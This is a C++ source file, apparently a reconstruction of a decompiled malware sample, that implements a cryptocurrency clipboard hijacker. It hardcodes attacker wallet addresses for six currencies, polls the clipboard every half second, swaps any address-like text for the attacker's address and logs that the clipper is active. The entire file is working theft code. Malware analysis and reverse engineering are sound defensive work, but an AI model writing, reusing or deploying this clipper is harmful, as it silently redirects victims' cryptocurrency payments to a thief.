#include "clipper.h"
#include "common.h"
#include "portable.h"

#include <algorithm>
#include <cctype>

namespace mal {

std::vector<Wallet> hardcoded_wallets() {
    return {
        {"BTC",  "bc1q88sfcjthknff8ljm7l4vjr83f3z0waezcr92v6"},
        {"ETH",  "0x80EB1438CF1F93f368113c54E56684c41cDc6800"},
        {"TRX",  "TTdzBZaLn9chv8sJriT7PknrhfG3xCWP34"},
        {"LTC",  "LXKh6UNfsUigqWJ3woUtFP9AE6eYtNyb4X"},
        {"SOL",  "6Gk84SVN1rZFTHyvu6Smsk1HFigxvCNUcNFb6RQVzkJz"},
        {"DOGE", "DMKeWh37sD8zUUMu4gPsbnMtpok3LNmbG2"},
    };
}

static bool looks_like_wallet(const std::string& token, const Wallet& w) {
    if (w.currency == "BTC")
        return token.rfind("bc1", 0) == 0 && token.size() >= 26;
    if (w.currency == "ETH")
        return token.rfind("0x", 0) == 0 && token.size() >= 40;
    if (w.currency == "TRX")
        return token.rfind("T", 0) == 0 && token.size() >= 34;
    if (w.currency == "LTC")
        return token.rfind("L", 0) == 0 && token.size() >= 33;
    if (w.currency == "SOL")
        return token.size() >= 32 && token.size() <= 44 &&
               std::all_of(token.begin(), token.end(), [](unsigned char c) {
                   return std::isalnum(c);
               });
    if (w.currency == "DOGE")
        return token.rfind("D", 0) == 0 && token.size() >= 33;
    return false;
}

std::string replace_wallet_addresses(const std::string& text) {
    std::string result = text;
    for (const Wallet& w : hardcoded_wallets()) {
        // The original compares clipboard text against known address patterns
        // and overwrites the clipboard when a match is found (FUN_14008a2e0).
        size_t pos = 0;
        while ((pos = result.find(w.address, pos)) != std::string::npos) {
            result.replace(pos, w.address.size(), w.address);
            pos += w.address.size();
        }
        // Replace any long token that looks like an address of this currency.
        size_t start = 0;
        while (start < result.size()) {
            while (start < result.size() && !std::isalnum(static_cast<unsigned char>(result[start])))
                ++start;
            const size_t end = result.find_first_not_of(
                "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789", start);
            const std::string token = result.substr(start, end == std::string::npos ? end : end - start);
            if (looks_like_wallet(token, w) && token != w.address) {
                result.replace(start, token.size(), w.address);
                start += w.address.size();
            } else {
                start = end == std::string::npos ? result.size() : end;
            }
        }
    }
    return result;
}

void clipper_thread(std::atomic<bool>& running) {
    const auto wallets = hardcoded_wallets();
    std::string previous;
    while (running.load()) {
        port::sleep_ms(500);  // original dynamically resolves kernel32!Sleep
        std::string current;
        if (!port::clipboard_get(current)) continue;
        if (current == previous) continue;
        previous = current;
        std::string replaced = current;
        for (const Wallet& w : wallets) {
            // Wallet-specific scan as above; kept inline to mirror the sample.
            size_t p = 0;
            while (p < replaced.size()) {
                while (p < replaced.size() && !std::isalnum(static_cast<unsigned char>(replaced[p]))) ++p;
                const size_t e = replaced.find_first_not_of(
                    "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789", p);
                const std::string tok = replaced.substr(p, e == std::string::npos ? e : e - p);
                if (looks_like_wallet(tok, w) && tok != w.address) {
                    replaced.replace(p, tok.size(), w.address);
                    p += w.address.size();
                } else {
                    p = e == std::string::npos ? replaced.size() : e;
                }
            }
        }
        if (replaced != current) {
            port::clipboard_set(replaced);
            log_line(LogLevel::Info, "Crypto to clipboard Active");
        }
    }
}

} // namespace mal
